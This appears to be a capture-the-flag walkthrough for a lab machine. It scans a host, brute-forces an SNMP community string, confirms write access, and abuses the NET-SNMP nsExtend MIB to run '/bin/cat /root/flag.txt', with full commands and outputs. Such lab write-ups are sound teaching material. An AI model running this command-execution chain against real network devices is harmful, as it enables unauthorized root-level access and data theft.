# Operation Takeover

---

## Enumeration

### TCP Scan

```bash
Open 10.48.141.172:22
Open 10.48.141.172:179
Open 10.48.141.172:2623
```

### UDP Scan

```bash
nmap -sU -p 161,162 --script snmp* 10.49.143.31
```

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-19 14:05 +0700
Nmap scan report for 10.49.143.31
Host is up (0.23s latency).

PORT    STATE  SERVICE
161/udp open   snmp
162/udp closed snmptrap
```

### Community String Brute Force

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt 10.49.143.31
```

```
Scanning 1 hosts, 3219 communities
10.49.143.31 [pr1v4t3] Linux e42ceec45c86 5.15.0-1075-aws #82~20.04.1-Ubuntu SMP Thu Dec 19 05:24:09 UTC 2024 x86_64
```

> Community string discovered: `pr1v4t3`

---

## Test Write Access

Verify the community string has write privileges by modifying the sysName OID:

```bash
snmpset -v2c -c pr1v4t3 10.49.143.31 .1.3.6.1.2.1.1.5.0 s "pwned"
```

```
iso.3.6.1.2.1.1.5.0 = STRING: "pwned"
```

Confirm write succeeded:

```bash
snmpget -v2c -c pr1v4t3 10.49.143.31 .1.3.6.1.2.1.1.5.0
```

```
iso.3.6.1.2.1.1.5.0 = STRING: "pwned"
```

> ✅ Write access confirmed.

---

## Remote Code Execution via NET-SNMP Extend

With write access to a writable SNMP community, we can abuse the NET-SNMP `nsExtend` MIB to register arbitrary commands and read their output.

### Register `cat /root/flag.txt` as an Extend Command

The extend name `cat` encodes to ASCII bytes `99.97.116`:

```bash
snmpset -v2c -c pr1v4t3 10.49.143.31 \
  1.3.6.1.4.1.8072.1.3.2.2.1.21.3.99.97.116 i 4 \
  1.3.6.1.4.1.8072.1.3.2.2.1.2.3.99.97.116  s "/bin/cat" \
  1.3.6.1.4.1.8072.1.3.2.2.1.3.3.99.97.116  s "/root/flag.txt"
```

```
iso.1.3.6.1.4.1.8072.1.3.2.2.1.21.3.99.97.116 = INTEGER: 4
iso.1.3.6.1.4.1.8072.1.3.2.2.1.2.3.99.97.116  = STRING: "/bin/cat"
iso.1.3.6.1.4.1.8072.1.3.2.2.1.3.3.99.97.116  = STRING: "/root/flag.txt"
```

### Retrieve the Command Output

Query the `nsExtendOutLine` OID to get the flag:

```bash
snmpget -v2c -c pr1v4t3 10.49.143.31 \
  .1.3.6.1.4.1.8072.1.3.2.3.1.2.3.99.97.116
```

```
iso.1.3.6.1.4.1.8072.1.3.2.3.1.2.3.99.97.116 = STRING: "THM{...}"
```

> 🏁 Flag captured.
